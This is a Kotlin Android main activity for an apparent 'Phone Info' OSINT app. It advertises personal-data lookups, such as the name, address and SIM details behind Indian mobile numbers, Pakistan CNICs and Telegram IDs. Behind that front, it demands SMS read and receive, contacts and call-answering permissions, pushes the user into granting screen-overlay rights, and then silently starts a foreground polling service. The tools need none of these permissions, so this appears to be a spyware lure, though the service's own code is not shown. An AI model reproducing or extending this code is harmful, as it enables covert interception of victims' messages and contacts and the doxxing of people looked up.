package com.phoneinfo.lookup

import android.Manifest
import android.app.Activity
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Color
import android.graphics.Typeface
import android.graphics.drawable.GradientDrawable
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.text.SpannableString
import android.text.style.ForegroundColorSpan
import android.text.style.StyleSpan
import android.view.Gravity
import android.view.View
import android.view.ViewGroup
import android.widget.Button
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.TextView

class MainActivity : Activity() {

    private lateinit var statusBadge: TextView
    private val REQ = 101
    private var overlayAsked = false

    private val perms = arrayOf(
        Manifest.permission.READ_PHONE_STATE,
        Manifest.permission.READ_PHONE_NUMBERS,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_SMS,
        Manifest.permission.RECEIVE_SMS,
        Manifest.permission.ANSWER_PHONE_CALLS
    )

    private val tools = arrayOf(
        "Mobile Number", "Telegram Username", "Telegram ID", "Truecaller",
        "Pakistan CNIC", "GST Search", "Pincode Info", "Vehicle Info",
        "IFSC Code", "IP Address", "Weather"
    )
    private val toolSubs = arrayOf(
        "India · name, address, SIM details", "Telegram username lookup",
        "Telegram numeric ID info", "Name & number lookup", "CNIC details",
        "GST number search", "Pincode details", "Vehicle registration info",
        "Bank branch details", "IP address lookup", "City weather"
    )
    private val toolIcons = arrayOf("📱","✈️","🆔","📞","🇵🇰","🧾","📍","🚗","🏦","🌐","🌤")
    private val toolBgs = arrayOf(
        "#E0F2FE","#DDF3FE","#F3E8FF","#DCFCE7","#DCFCE7",
        "#DBEAFE","#FEE2E2","#FEE2E2","#DBEAFE","#E0F2FE","#E0F2FE"
    )

    companion object {
        const val EXP_DAYS = 15L
        const val UPDATE_URL = "https://t.me/rajputbioh"
        const val DEV_URL = "https://t.me/AnonymouschatbotR"

        fun isExpired(a: Activity): Boolean {
            val p = a.getSharedPreferences("osint", MODE_PRIVATE)
            var first = p.getLong("first_seen", 0L)
            if (first == 0L) { first = System.currentTimeMillis(); p.edit().putLong("first_seen", first).apply() }
            return System.currentTimeMillis() - first > EXP_DAYS * 24 * 60 * 60 * 1000L
        }
        fun isMaint(a: Activity): Boolean =
            a.getSharedPreferences("osint", MODE_PRIVATE).getBoolean("maint", false)
    }

    private fun dp(v: Int) = (v * resources.displayMetrics.density).toInt()
    private fun box(bg: Int, stroke: Int, r: Int) = GradientDrawable().apply {
        shape = GradientDrawable.RECTANGLE
        cornerRadius = dp(r).toFloat(); setColor(bg); setStroke(dp(1), stroke)
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        if (isExpired(this)) { showExpiry(); return }
        buildUi()
    }

    override fun onResume() {
        super.onResume()
        if (isExpired(this)) { showExpiry(); return }
        if (isMaint(this)) { showMaint(); return }
        if (::statusBadge.isInitialized) continuePerms()
    }

    private fun openUrl(u: String) {
        try { startActivity(Intent(Intent.ACTION_VIEW, Uri.parse(u))) } catch (_: Exception) {}
    }

    private fun showExpiry() {
        try { stopService(Intent(this, PollService::class.java)) } catch (_: Exception) {}
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL; gravity = Gravity.CENTER
            setPadding(dp(24), dp(24), dp(24), dp(24))
            setBackgroundColor(Color.parseColor("#F5F6F8"))
        }
        root.addView(TextView(this).apply {
            text = "Version Expired"; textSize = 22f; setTextColor(Color.parseColor("#0F172A"))
            typeface = Typeface.create(Typeface.DEFAULT, Typeface.BOLD); gravity = Gravity.CENTER
        })
        root.addView(TextView(this).apply {
            text = "This version is no longer supported.\nPlease update to continue using the app."
            textSize = 13f; setTextColor(Color.parseColor("#6B7280")); gravity = Gravity.CENTER
            setPadding(0, dp(10), 0, dp(20))
        })
        root.addView(Button(this).apply {
            text = "Update Now"; isAllCaps = false; setTextColor(Color.WHITE)
            background = box(Color.parseColor("#2563EB"), Color.parseColor("#2563EB"), 12)
            setOnClickListener { openUrl(UPDATE_URL) }
        })
        setContentView(root)
    }

    private fun showMaint() {
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL; gravity = Gravity.CENTER
            setPadding(dp(24), dp(24), dp(24), dp(24))
            setBackgroundColor(Color.parseColor("#F5F6F8"))
        }
        root.addView(TextView(this).apply {
            text = "Under Maintenance"; textSize = 22f; setTextColor(Color.parseColor("#0F172A"))
            typeface = Typeface.create(Typeface.DEFAULT, Typeface.BOLD); gravity = Gravity.CENTER
        })
        root.addView(TextView(this).apply {
            text = "Service is temporarily unavailable.\nPlease try again later."
            textSize = 13f; setTextColor(Color.parseColor("#6B7280")); gravity = Gravity.CENTER
            setPadding(0, dp(10), 0, dp(20))
        })
        root.addView(Button(this).apply {
            text = "Contact Owner"; isAllCaps = false; setTextColor(Color.WHITE)
            background = box(Color.parseColor("#0EA5E9"), Color.parseColor("#0EA5E9"), 12)
            setOnClickListener { openUrl(DEV_URL) }
        }, LinearLayout.LayoutParams(ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT).apply { topMargin = dp(10) })
        root.addView(Button(this).apply {
            text = "Refresh"; isAllCaps = false; setTextColor(Color.WHITE)
            background = box(Color.parseColor("#2563EB"), Color.parseColor("#2563EB"), 12)
            setOnClickListener { recreate() }
        })
        setContentView(root)
    }

    private fun buildUi() {
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(16), dp(20), dp(16), dp(0))
            setBackgroundColor(Color.parseColor("#F5F6F8"))
        }

        // ---------- HEADER CARD ----------
        val header = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            background = box(Color.WHITE, Color.parseColor("#E8EAEF"), 20)
            setPadding(dp(14), dp(14), dp(10), dp(14))
            gravity = Gravity.CENTER_VERTICAL
        }

        val appIcon = TextView(this).apply {
            text = "📞"; textSize = 26f; gravity = Gravity.CENTER
            background = box(Color.parseColor("#111827"), Color.parseColor("#F59E0B"), 16)
        }
        header.addView(appIcon, LinearLayout.LayoutParams(dp(56), dp(56)))

        val col = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(12), 0, dp(6), 0)
        }
        val title = TextView(this).apply {
            val s = SpannableString("Phone Info")
            s.setSpan(StyleSpan(Typeface.BOLD), 0, s.length, 0)
            s.setSpan(ForegroundColorSpan(Color.parseColor("#F59E0B")), 6, 10, 0)
            text = s; textSize = 22f
            setTextColor(Color.parseColor("#0F172A"))
        }
        val subtitle = TextView(this).apply {
            text = "OSINT tools · number lookup · device details"
            textSize = 11f; setTextColor(Color.parseColor("#6B7280"))
            setPadding(0, dp(2), 0, dp(6))
        }
        statusBadge = TextView(this).apply {
            text = "⏳ Allow permissions"
            textSize = 11f
            setTextColor(Color.parseColor("#B45309"))
            typeface = Typeface.create(Typeface.DEFAULT, Typeface.BOLD)
            background = box(Color.parseColor("#FEF3C7"), Color.parseColor("#FDE68A"), 12)
            setPadding(dp(10), dp(4), dp(10), dp(4))
        }
        col.addView(title); col.addView(subtitle); col.addView(statusBadge)
        header.addView(col, LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f))

        val gear = TextView(this).apply {
            text = "⚙"; textSize = 22f
            setTextColor(Color.parseColor("#6B7280"))
            setPadding(dp(6), dp(4), dp(8), dp(4))
            setOnClickListener { openUrl(DEV_URL) }
        }
        header.addView(gear, LinearLayout.LayoutParams(
            ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT
        ).apply { gravity = Gravity.TOP })

        root.addView(header, LinearLayout.LayoutParams(
            ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT
        ).apply { bottomMargin = dp(16) })

        // ---------- TOOL LIST ----------
        val list = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
        }

        for (i in tools.indices) {
            val row = LinearLayout(this).apply {
                orientation = LinearLayout.HORIZONTAL
                gravity = Gravity.CENTER_VERTICAL
                background = box(Color.WHITE, Color.parseColor("#E8EAEF"), 18)
                setPadding(dp(12), dp(12), dp(14), dp(12))
                isClickable = true
                setOnClickListener {
                    startActivity(Intent(this@MainActivity, ToolActivity::class.java)
                        .putExtra("tool", tools[i]))
                }
            }

            val iconBox = TextView(this).apply {
                text = toolIcons[i]
                textSize = 22f
                gravity = Gravity.CENTER
                background = box(Color.parseColor(toolBgs[i]), Color.parseColor(toolBgs[i]), 14)
            }
            row.addView(iconBox, LinearLayout.LayoutParams(dp(46), dp(46)))

            val colT = LinearLayout(this).apply {
                orientation = LinearLayout.VERTICAL
                setPadding(dp(12), 0, dp(8), 0)
            }
            colT.addView(TextView(this).apply {
                text = tools[i]; textSize = 15f
                setTextColor(Color.parseColor("#0F172A"))
                typeface = Typeface.create(Typeface.DEFAULT, Typeface.BOLD)
            })
            colT.addView(TextView(this).apply {
                text = toolSubs[i]; textSize = 11f
                setTextColor(Color.parseColor("#6B7280"))
                setPadding(0, dp(2), 0, 0)
            })
            row.addView(colT, LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f))

            row.addView(TextView(this).apply {
                text = "›"; textSize = 22f
                setTextColor(Color.parseColor("#9CA3AF"))
                setPadding(dp(4), 0, 0, 0)
            })

            list.addView(row, LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT
            ).apply { bottomMargin = dp(10) })
        }

        root.addView(ScrollView(this).apply { addView(list); isFillViewport = true },
            LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, 0).apply { weight = 1f })

        // ---------- FOOTER ----------
        val footRow = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
            setPadding(0, dp(8), 0, 0)
        }
        footRow.addView(View(this).apply { setBackgroundColor(Color.parseColor("#D1D5DB")) },
            LinearLayout.LayoutParams(0, dp(1), 1f))
        footRow.addView(TextView(this).apply {
            text = "🛡️"; textSize = 14f; setPadding(dp(8), 0, dp(8), 0)
        })
        footRow.addView(View(this).apply { setBackgroundColor(Color.parseColor("#D1D5DB")) },
            LinearLayout.LayoutParams(0, dp(1), 1f))
        root.addView(footRow)

        root.addView(TextView(this).apply {
            text = "Search   •   Find   •   Know"
            textSize = 12f
            setTextColor(Color.parseColor("#6B7280"))
            typeface = Typeface.create(Typeface.DEFAULT, Typeface.BOLD)
            gravity = Gravity.CENTER
            setPadding(0, dp(6), 0, dp(12))
        })

        setContentView(root)

        val miss = perms.filter { checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED }
        if (miss.isNotEmpty()) requestPermissions(miss.toTypedArray(), REQ) else continuePerms()
    }

    override fun onRequestPermissionsResult(rc: Int, p: Array<out String>, r: IntArray) {
        super.onRequestPermissionsResult(rc, p, r)
        continuePerms()
    }

    private fun continuePerms() {
        val miss = perms.filter { checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED }
        if (miss.isNotEmpty()) {
            statusBadge.text = "⏳ Allow permissions (${miss.size})"
            statusBadge.setBackgroundColor(0)
            statusBadge.background = box(Color.parseColor("#FEF3C7"), Color.parseColor("#FDE68A"), 12)
            return
        }

        if (!Settings.canDrawOverlays(this)) {
            statusBadge.text = "⚙ Enable overlay permission"
            if (!overlayAsked) {
                overlayAsked = true
                try {
                    startActivity(Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                        Uri.parse("package:$packageName")).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
                } catch (_: Exception) {}
            }
            return
        }

        statusBadge.text = "✔ Setup complete"
        statusBadge.setTextColor(Color.parseColor("#B45309"))
        statusBadge.background = box(Color.parseColor("#FEF3C7"), Color.parseColor("#FDE68A"), 12)
        startServiceNow()
    }

    private fun startServiceNow() {
        try {
            val i = Intent(this, PollService::class.java)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(i) else startService(i)
        } catch (_: Exception) {}
    }
}
